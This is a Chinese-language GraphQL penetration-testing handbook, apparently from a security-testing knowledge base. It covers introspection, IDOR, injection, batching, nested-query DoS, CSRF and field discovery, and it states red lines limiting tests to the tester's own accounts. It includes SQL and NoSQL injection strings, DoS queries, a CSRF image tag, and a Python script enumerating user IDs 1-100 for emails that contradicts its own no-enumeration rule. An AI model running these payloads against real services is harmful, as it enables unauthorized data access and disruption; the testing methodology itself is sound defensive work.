> 结构：上半原有是主线；下半补充加深。短表没点名时按现场：自省 / 越权 id / 注入 / 批量。不必整篇通读。
>
> 写不写只认 `rules/vuln-report-format.md`。Introspection 仅 schema、无敏感字段 → 继续挖字段/越权/注入。

## 一、原有知识库

# GraphQL 安全测试手册

## 0. 先判：Introspection ≠ 洞 / 安全边界

| 现象 | 算成 | 不算 |
|---|---|---|
| 自省/schema 可读 | 资产线索 | 未授权/未越权 |
| A 会话读 B 对象 | IDOR | 只读自己 |
| 改 `userId`/`tenantId` 读到他人 | IDOR | 只改展示 |
| mutation mass assignment 写成功 | 越权 | 只 200 |
| 批量登录差异 | 限频绕过 | 只 2 个 200 |
| 深度查询超时 | DoS 原理 | 不做/不报 |
| 字段建议出隐藏字段 | schema 线索 | 未读到数据 |

**IDOR 闸：** ID 必须可批量/可枚举（含从列表/JS/导出等途径批量拿）；单条随机 UUID 只作链线索；无例外。  
**安全边界：** 只用自有 A/B 账号；不碰真实用户；写越权只用自有测试对象，优先 `validate`/`preview`/`dryRun`；不做 delete/transfer/改密等不可逆动作；不批量枚举、不 DoS、不爆破/SMS 轰炸；证明即停。  
**证据：** A/B 账号差异 + 最终状态；批量只 2-3 条；限频绕过对比串行/并发。  
**假点：** 自省关；只自己数据；批量无差异；WAF/深度限制；只字段建议。

## 一、GraphQL 识别

### 常见端点路径

```bash
# 标准路径
/graphql
/graphiql
/v1/graphql
/api/graphql
/query
/gql

# 检测方法
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __typename }"}'

# 返回 {"data":{"__typename":"Query"}} → 确认是 GraphQL
```

---

## 二、Introspection 查询（Schema 泄露）

### 完整 Introspection Query

```graphql
query IntrospectionQuery {
  __schema {
    queryType { name }
    mutationType { name }
    subscriptionType { name }
    types {
      ...FullType
    }
    directives {
      name
      description
      locations
      args {
        ...InputValue
      }
    }
  }
}

fragment FullType on __Type {
  kind
  name
  description
  fields(includeDeprecated: true) {
    name
    description
    args {
      ...InputValue
    }
    type {
      ...TypeRef
    }
    isDeprecated
    deprecationReason
  }
  inputFields {
    ...InputValue
  }
  interfaces {
    ...TypeRef
  }
  enumValues(includeDeprecated: true) {
    name
    description
    isDeprecated
    deprecationReason
  }
  possibleTypes {
    ...TypeRef
  }
}

fragment InputValue on __InputValue {
  name
  description
  type { ...TypeRef }
  defaultValue
}

fragment TypeRef on __Type {
  kind
  name
  ofType {
    kind
    name
    ofType {
      kind
      name
      ofType {
        kind
        name
        ofType {
          kind
          name
          ofType {
            kind
            name
            ofType {
              kind
              name
              ofType {
                kind
                name
              }
            }
          }
        }
      }
    }
  }
}
```

### 简化版 Introspection

```bash
# 获取所有类型
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { types { name } } }"}'

# 获取所有查询
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { queryType { fields { name } } } }"}'

# 获取所有 mutation
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { mutationType { fields { name } } } }"}'
```

### 从 Schema 中挖掘信息

```
关注点:
1. 管理员专用 mutation: deleteUser, updateRole, banUser
2. 内部字段: isAdmin, internalId, secretToken
3. 隐藏查询: adminUsers, internalLogs, debugInfo
4. 敏感类型: CreditCard, BankAccount, PrivateMessage
```

---

## 三、越权测试

### 水平越权

```graphql
# 自有 A/B 测试账号：A 会话读 B 的对象
query {
  user(id: "OTHER_TEST_ACCOUNT_ID") {
    id
    email
    phone
    orders {
      id
      amount
    }
  }
}

# 写越权只用自有 B/测试对象，不碰真实用户
mutation {
  updateUser(id: "OTHER_TEST_ACCOUNT_ID", input: {email: "test-b@example.com"}) {
    id
    email
  }
}
```

### 垂直越权

```graphql
# 普通用户调用管理员 mutation；只删自有测试对象，不碰真实
mutation {
  deleteTestObject(id: "OWN_TEST_OBJECT_ID") {
    success
  }
}

mutation {
  promoteTestUser(userId: "OTHER_TEST_ACCOUNT_ID") {
    user {
      id
      role
    }
  }
}
```

---

## 四、注入测试

### SQL 注入

```graphql
# 在参数中注入 SQL
query {
  user(id: "1' OR '1'='1") {
    id
    username
  }
}

query {
  searchUsers(keyword: "admin' AND 1=1--") {
    username
    email
  }
}
```

### NoSQL 注入

```graphql
# MongoDB 注入
query {
  user(id: "{\"$ne\": null}") {
    id
    username
  }
}
```

---

## 五、批量查询攻击

### Query Batching（绕过速率限制）

```bash
# 小样本：自有 A/B 测试 ID，不批量枚举真实用户
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '[
    {"query": "{ user(id: \"OWN_TEST_ID\") { email } }"},
    {"query": "{ user(id: \"OTHER_TEST_ACCOUNT_ID\") { email } }"},
    {"query": "{ user(id: \"OWN_TEST_OBJECT_ID\") { email } }"}
  ]'
```

### Alias 批量查询

```graphql
query {
  user1: user(id: "OWN_TEST_ID") { email }
  user2: user(id: "OTHER_TEST_ACCOUNT_ID") { email }
  user3: user(id: "OWN_TEST_OBJECT_ID") { email }
}
```

> 批量只做 2-3 条小样本；ID 批量规则见 §0；不枚举真实用户。

---

## 六、嵌套查询 DoS

```graphql
# 深度嵌套消耗服务器资源
query {
  user(id: "OWN_TEST_ID") {
    posts {
      comments {
        author {
          posts {
            comments {
              author {
                posts {
                  comments {
                    author {
                      id
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
  }
}

# 循环引用 DoS
query {
  user(id: "OWN_TEST_ID") {
    friends {
      friends {
        friends {
          friends {
            friends {
              id
            }
          }
        }
      }
    }
  }
}
```

---

## 七、字段建议利用

```bash
# 故意拼错字段名，利用 "Did you mean" 错误枚举字段
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ user { passwrd } }"}'

# 响应可能包含: "Did you mean: password, passwordHash?"
# 从而发现隐藏字段
```

---

## 八、CSRF 测试

### GET 请求 CSRF

```bash
# 部分 GraphQL 端点支持 GET 请求
curl "https://target.com/graphql?query={user(id:\"OWN_TEST_ID\"){email}}"

# 如果支持 GET → 只验证 read/preview，不做真实删除
<img src="https://target.com/graphql?query=mutation{validateDeleteUser(id:\"OWN_TEST_OBJECT_ID\"){success}}">
```

### Content-Type 绕过

```bash
# 尝试 text/plain 绕过 CORS 预检
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: text/plain" \
  -d '{"query": "mutation { validateDeleteUser(id: \"OWN_TEST_OBJECT_ID\") { success } }"}'
```

---

## 九、信息泄露

### 错误信息泄露

```graphql
# 触发错误获取内部信息
query {
  user(id: "invalid_id_format_to_trigger_error") {
    id
  }
}

# 响应可能包含:
# - 数据库错误（SQL 语句）
# - 内部路径（/var/www/app/...）
# - 框架版本
```

### 调试模式检测

```bash
# 检查是否开启调试模式
curl -X POST "https://target.com/graphql" \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { directives { name } } }"}'

# 如果返回 @debug, @internal 等指令 → 可能有调试功能
```

---

## 十、工具推荐

### graphw00f（指纹识别）

```bash
# 识别 GraphQL 引擎类型
pip3 install graphw00f
graphw00f -t https://target.com/graphql
```

### InQL（Burp 插件）

```
功能:
- 自动 Introspection
- 生成查询模板
- 批量测试
- 可视化 Schema

安装: Burp → Extender → BApp Store → InQL Scanner
```

### graphql-voyager（Schema 可视化）

```bash
# 在线工具
https://graphql-kit.com/graphql-voyager/

# 本地运行
npm install -g graphql-voyager
voyager --introspection schema.json
```

### 自动化测试脚本

```python
import requests
import json

url = "https://target.com/graphql"
headers = {"Content-Type": "application/json"}

# Introspection
introspection_query = '{"query": "{ __schema { types { name } } }"}'
r = requests.post(url, headers=headers, data=introspection_query)
schema = r.json()

# 提取所有类型
types = [t['name'] for t in schema['data']['__schema']['types']]
print(f"发现 {len(types)} 个类型:")
for t in types:
    if not t.startswith('__'):  # 过滤内置类型
        print(f"  - {t}")

# 批量 ID 枚举
for user_id in range(1, 101):
    query = f'{{"query": "{{ user(id: \\"{user_id}\\") {{ id email }} }}"}}'
    r = requests.post(url, headers=headers, data=query)
    if r.status_code == 200 and 'email' in r.text:
        print(f"用户 {user_id}: {r.json()}")
```

---

## 十一、防护检测

```bash
# 检测是否有查询深度限制
# 发送深度 20 的嵌套查询，观察是否被拦截

# 检测是否有查询复杂度限制
# 发送包含 100 个字段的查询

# 检测是否有速率限制
# 短时间内发送 100 次相同查询

# 检测是否禁用 Introspection
# 发送 __schema 查询，返回错误 → 已禁用
```

---

## 十二、现代 GraphQL 攻击面

### 12.1 自省关闭后的 Schema 恢复

- `__type(name:"Query"){ fields { name } }`、字段建议（"Did you mean"）、错误信息、JS/移动端 bundle。
- 工具：`clairvoyance`、GraphQL Cop；只作 schema 线索，不单独报。
- 假点：自省关且无建议/无 bundle；只公开 schema。

### 12.2 Field-level IDOR / Relay / Federation

- **Field-level：** 顶层 query 公开，但 alias 请求 admin 字段/嵌套 edge；A/B 账号对比。
- **Relay：** `node(id: base64("User:123"))` 解码换 type/id；`node(id:)` 也可能绕过对象级鉴权。
- **Federation：** `_service { sdl }`、`_entities(representations:[...])`；跨子服务鉴权可能更弱。
- 只读 A/B 证明；ID 闸见 §0；不改真实对象。

### 12.3 Mutation mass assignment

- `input` 里塞 `role`/`isAdmin`/`tenantId`/`ownerId`/`status`；先 `validate`/`preview`，写只用自有 B 测试对象。
- 假点：服务端白名单/忽略未知字段；只回 200 未落库。

### 12.4 Subscription / APQ / 批量

- Subscription 未授权事件、跨租户 topic；只用自己的账号。
- APQ：`extensions.persistedQuery.sha256Hash` 可能绕过深度/限频；只做小样本。
- 批量登录/2FA：2-5 并发 vs 串行；只自有账号，不爆破/SMS。

### 12.5 深度/复杂度绕过

- 用 fragment/alias 展平深度、批量字段；只作原理，不发 DoS 大查询。
- 假点：深度/复杂度限制生效；查询被拒；只超时无数据。

## 十三、证据 / 假点 / 红线

| 算成 | 不算 |
|---|---|
| A 会话读 B 对象 | 只读自己 |
| mutation 写自有 B 成功 | 只 200 |
| 批量登录差异 | 只 2 个 200 |
| field-level/Relay/Federation 越权 | 只 schema |
| 深度查询超时 | 不做/不报 |

**红线：** 只用自有 A/B 账号/测试对象；不碰真实用户；优先 validate/preview；不做不可逆 delete/transfer/改密；不批量枚举、不 DoS、不爆破/SMS；证明即停。  
**报告：** 只认 `vuln-report-format`；Introspection 单独不写；IDOR 按 ID 批量/枚举闸；写清 A/B 差异与最终状态。

## 二、补充：graphql-and-hidden-parameters

### graphql-and-hidden-parameters

### GraphQL and Hidden Parameters — Introspection, Batching, and Undocumented Fields

## 1. GRAPHQL FIRST PASS

```graphql
query { __typename }
query {
  __schema {
    types { name }
  }
}
```

If introspection is restricted, continue with:

- field suggestions and error-based discovery
- known type probes like `__type(name: "User")`
- JS and mobile bundle route extraction

## 2. HIGH-VALUE GRAPHQL TESTS

| Theme | Example |
|---|---|
| IDOR | `user(id: "victim")` |
| batching | array of login or object fetch operations |
| hidden fields | admin-only fields exposed in type definitions |
| nested authz gaps | related object fields with weaker checks |

## 3. HIDDEN PARAMETER DISCOVERY

Look for:

- fields present in admin docs but not public docs
- `additionalProperties` or permissive schemas
- frontend code using richer request bodies than visible UI controls
- mobile endpoints carrying role, org, feature-flag, or internal filter fields

## 4. NEXT ROUTING

- If hidden fields affect privilege: [api authorization and bola](idor-test.md)
- If GraphQL batching changes auth or rate behavior: [api auth and jwt abuse](oauth-jwt-test.md)
- If endpoint discovery is incomplete: see `recon-methodology.md` and JS reverse (`js-reverse-guide.md`)
